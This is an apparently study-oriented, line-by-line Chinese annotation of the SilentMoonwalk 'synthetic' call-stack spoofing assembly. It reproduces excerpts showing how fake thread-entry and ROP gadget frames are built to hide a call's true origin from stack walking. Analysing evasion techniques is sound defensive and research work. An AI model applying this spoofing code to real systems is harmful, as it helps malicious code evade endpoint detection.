# 拆解注释：`SyntheticSpoofer.asm`（SilentMoonwalk 的 Synthetic 伪造调用栈）

- 原文件：`上游原文/SilentMoonwalk/SilentMoonwalk/include/asm/SyntheticSpoofer.asm`，行范围 1–297（全文；正文注释覆盖 63–294）
- 配套：`上游原文/SilentMoonwalk/SilentMoonwalk/include/Spoof.h`（`SPOOFER` 结构）、`上游原文/SilentMoonwalk/SilentMoonwalk/SilentMoonwalk.cpp:18`（`CALL_STACK_TYPE` 宏决定走本路径）
- 上游：klezvirus/SilentMoonwalk，commit `c9ad49f9d0a0e84c6345a991b82e011b03f6f8a6`，BSD-3-Clause（`上游原文/SilentMoonwalk/LICENSE`）
- 说明：代码为节选，行号对应上游文件；注释为整理者所加。仅静态阅读，未编译、未汇编。

## 1. 与 Desync 版本的结构差异

- Desync 版直接复用此刻的 rsp，只造“两帧假帧 + ROP”。
- Synthetic 版先用 `sub rsp, 200h`（行 85）预留一块固定大小的空间，再 `mov rbp, rsp`（行 86），把整块空间当“缝合用的栈”。这样它能把 `RtlUserThreadStart`、`BaseThreadInitThunk` 这些“线程入口帧”也塞进去，让回溯出来的链一直走到线程起点为止（作者在上游 README 里称这种为“synthetic”，并注明默认禁用）。
- 恢复寄存器多保存了一个 `r15`（行 69、199），因为 `handle_*_synthetic` 使用 r15 做中转（行 244–247）。

## 2. `spoof_call_synthetic`（行 63–192）

```asm
spoof_call_synthetic proc   ; 63  rcx = PSPOOFER
    mov [rsp+08h], rbp      ; 67
    mov [rsp+10h], rbx      ; 68
    mov [rsp+18h], r15      ; 69  多存一份 r15
    mov rbx, [rcx].SPOOFER.JmpRbxGadget ; 73
    mov [rsp+20h], rbx      ; 74  把 gadget 地址放进影子区
    mov rbx, rsp            ; 75
    add rbx, 20h            ; 76
    mov [rcx].SPOOFER.JmpRbxGadgetRef, rbx ; 77
    sub rsp, 200h           ; 85  预留缝合栈
    mov rbp, rsp            ; 86  rbp 指向 200h 空间的底部
    lea rax, restore_synthetic ; 91
    push rax                ; 92
    lea rbx, [rsp]          ; 97
```

行 85 的 200h 是硬编码：足够容纳下面所有“帧 + 填充”，但一旦 `AddRspXGadgetFrameSize` 或 gadget 的 frame size 过大就可能溢出到 200h 之外（结构上仍靠 rbp 定位，不是靠大小算的），这一点在机制文“失败条件”中说明。

```asm
    push [rcx].SPOOFER.FirstFrameFunctionPointer ; 105
    add qword ptr [rsp], 20h                     ; 106  第一帧入口 + 0x20
    mov rax, [rcx].SPOOFER.ReturnAddress          ; 108
    sub rax, [rcx].SPOOFER.FirstFrameSize         ; 109
    sub rsp, [rcx].SPOOFER.SecondFrameSize        ; 110
    mov r10, [rcx].SPOOFER.StackOffsetWhereRbpIsPushed ; 111
    mov [rsp+r10], rax                            ; 112  第二帧内写入第一帧的返回地址
```

行 105–112 与 Desync 版对应段几乎相同，区别是偏移用常量 `20h` 而非随机偏移——作者设计 Synthetic 时并不追求每次变化。

```asm
    xor rax, rax            ; 118  rax = 0
    push rax                ; 119  “切断”回溯：0 作为 RtlUserThreadStart 的返回地址
```

行 118–119 是 Synthetic 的关键动作：把 0 压到栈上，回溯器走到 `RtlUserThreadStart` 时读到返回地址 0 就停止，之后不会再往上追到引擎真实的调用者（否则假帧会与实际线程入口的帧叠在一起，出现不连续）。注释在行 115–117 里也明确说“the 0 pushed in this position will be the return address of the next frame 'RtlUserThreadStart'”。

```asm
    mov rax, [rcx].SPOOFER.FirstFrameFunctionPointer ; 126
    sub rax, [rcx].SPOOFER.FirstFrameSize             ; 127
    sub rsp, [rcx].SPOOFER.RtlUserThreadStartFrameSize ; 128
    mov [rsp+30h], rax                                ; 129
    push [rcx].SPOOFER.RtlUserThreadStartAddress      ; 135  RtlUserThreadStart
    add qword ptr [rsp], 21h                          ; 136  +0x21：常见返回点在函数内 0x21 处
    sub rsp, [rcx].SPOOFER.BaseThreadInitThunkFrameSize ; 138
    push [rcx].SPOOFER.BaseThreadInitThunkAddress      ; 144  BaseThreadInitThunk
    add qword ptr [rsp], 14h                           ; 145  +0x14
    mov rax, [rcx].SPOOFER.RtlUserThreadStartAddress   ; 147
    sub rax, [rcx].SPOOFER.RtlUserThreadStartFrameSize ; 148
    sub rsp, [rcx].SPOOFER.JmpRbxGadgetFrameSize       ; 149
    mov [rsp+30h], rax                                 ; 150
```

行 135–150 造了两层“线程入口帧”。`+0x21`、`+0x14` 是作者在 Windows 10 21H2 上观察到的常见返回点偏移（见上游 README 的 windbg 输出）；它们是硬编码的，版本一变就可能不再命中真实代码也说不定仍落在函数体内，但 unwind 信息可能对不上。

```asm
    push [rcx].SPOOFER.JmpRbxGadget   ; 160
    mov rax, [rcx].SPOOFER.BaseThreadInitThunkAddress ; 162
    sub rax, [rcx].SPOOFER.SecondFrameSize             ; 163
    sub rsp, [rcx].SPOOFER.AddRspXGadgetFrameSize       ; 164
    mov [rsp+30h], rax                                   ; 165
    mov r10, [rcx].SPOOFER.JmpRbxGadget                  ; 167
    mov [rsp+38h], r10                                    ; 168
    push [rcx].SPOOFER.AddRspXGadget                      ; 173
    mov rax, [rcx].SPOOFER.AddRspXGadgetFrameSize          ; 176
    mov [rbp+28h], rax                                     ; 177  存到 rbp+0x28（对应 restore_synthetic 的栈布局）
    mov rax, [rbp+28h]                                     ; 184
    mov [rsp+28h], rax                                     ; 185
    mov rax, [rbp+30h]                                     ; 186
    mov [rsp+30h], rax                                     ; 187
    mov rax, [rcx].SPOOFER.SpoofFunctionPointer            ; 188
    jmp parameter_handler_synthetic                        ; 190
    jmp execute_synthetic                                  ; 191
spoof_call_synthetic endp                                  ; 192
```

行 160–177 再铺 `jmp [rbx]`+`add rsp` 的 ROP 帧；行 184–188 把保存在 rbp 附近的几个值补写到 rsp 顶部，保证跳进目标函数时（rsp 指向伪造栈顶）参数与返回地址都在约定位置。

## 3. `restore_synthetic`（行 194–201）

```asm
restore_synthetic proc      ; 194
    mov rsp, rbp            ; 195  回到 200h 空间的底部
    add rsp, 200h           ; 196  跳出预留区，回到真正的原栈
    mov rbp, [rsp+08h]      ; 197
    mov rbx, [rsp+10h]      ; 198
    mov r15, [rsp+18h]      ; 199
    ret                     ; 200
restore_synthetic endp      ; 201
```

与 Desync 版 `restore` 比较：多一根 `add rsp, 200h`，因为这里 rbp 指向的是预留区底部，而不是原本 rsp 的位置。

## 4. 参数处理（行 203–294）

结构与 Desync 版完全一致：`parameter_handler_synthetic`（行 203–241）按 `Nargs` 级联到 `handle_eight_synthetic`…`handle_none_synthetic`；`handle_*_synthetic` 行 243–286 把 `Arg05`–`Arg08` 写到 `[rsp+30h]`–`[rsp+48h]`，`Arg01`–`Arg04` 写到 rcx/rdx/r8/r9；`execute_synthetic`（行 292–294）`jmp qword ptr rax`。被注释掉的分配逻辑（行 208–219）表明作者曾想按参数个数动态 `sub rsp`，最终没启用；C 侧在 `SilentMoonwalk.cpp:297-299` 改为把 `add rsp` 立即数加大来抵消。

```asm
handle_eight_synthetic proc ; 243
    push r15                ; 244
    mov r15, [rcx].SPOOFER.Arg08 ; 245
    mov [rsp+48h], r15      ; 246  第 8 参数（栈参数）
    pop r15                 ; 247
    jmp handle_seven_synthetic ; 248
handle_eight_synthetic endp ; 249
...
handle_four_synthetic proc  ; 271
    mov r9, [rcx].SPOOFER.Arg04 ; 272
    jmp handle_three_synthetic  ; 273
handle_four_synthetic endp  ; 274
...
handle_none_synthetic proc  ; 288
    jmp execute_synthetic   ; 289
handle_none_synthetic endp  ; 290
execute_synthetic proc      ; 292
    jmp qword ptr rax       ; 293
execute_synthetic endp      ; 294
```

## 5. 要点

- Synthetic = 在一个新开出的 200h 栈区里，按真实线程入口（`BaseThreadInitThunk`+`0x14`、`RtlUserThreadStart`+`0x21`）再拼两层“看起来像起点”的帧，并用压入 0 的方式把回溯截停在这两层之上。
- 与 Desync 的区别：Desync 是“把当前的栈临时改一改，让回溯器把当前调用链读成另一个人”，并在目标函数返回前经 ROP 还原；Synthetic 是“另起一块小栈，硬拼出一条自洽的线程栈”，把调用主体整体搬进去。
- 行 136/145 的 `+0x21`、`+0x14` 是 Windows 10 21H2 经验值；行 85 的 200h 是硬编码容量；这两处是本路径最明显的版本/型号敏感点。
